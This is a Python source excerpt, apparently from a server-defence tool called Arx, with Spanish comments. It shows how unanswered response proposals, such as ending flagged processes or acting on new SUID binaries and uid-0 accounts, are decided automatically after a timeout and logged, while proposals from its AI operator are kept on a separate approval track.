        return group in _PERSIST_GROUPS and priv in ("user", "service")
    if kind in ("suid_new", "sgid_new", "file_caps_new"):
        return priv in ("user", "service")
    if kind == "uid0_account":
        return True
    return False


def _decide_process(p: dict) -> dict | None:
    """Un pendiente de proceso (lo retenido): sus procesos registrados, por su identidad, nunca «todos los de ese
    programa» (`_kill_and_quarantine`, que lo decide una persona, mata cualquier nginx o python del servidor y borra
    el binario: revisión de seguridad de P0). Y solo se quita el programa si es un dropper del actor."""
    from arx.modules import response
    with config.locked():
        pend = response._load_pending()
        if not any(x.get("id") == p["id"] for x in pend):
            return None
        response._save_pending([x for x in pend if x.get("id") != p["id"]])
    t = p.get("target") or {}
    user, _ips = actor_of({"kind": p.get("kind"), "target": t})
    return {**p, "executed": _end({"target": t}, user) or tr("no process left alive")}


def decide_pending(after_s: int, now: datetime | None = None) -> list[dict]:
    from arx.modules import response
    now = now or _now()
    out = []
    for p in list(response._load_pending()):
        try:
            at = datetime.fromisoformat(str(p.get("at")))
        except (TypeError, ValueError):
            continue
        if (now - at).total_seconds() < after_s or p.get("ai_action") or not _decidable(p):
            continue   # lo que propuso el operador IA sigue sus niveles: no se decide aquí
        if p.get("kind") in ("processes", "executables"):
            item = _decide_process(p)
        else:
            item = response.authorize_pending(p["id"])
        if not item:
            continue
        summary = tr("Arx decided on its own after {s} s without an answer: {what} → {done}", s=after_s,
                     what=str(p.get("detail") or "")[:160], done=str(item.get("executed") or "")[:240])
        response.record({"kind": "decided_alone", "sev": p.get("sev"), "detail": p.get("detail"), "result": summary})
        out.append({"summary": summary, "pending": p["id"]})
    return out
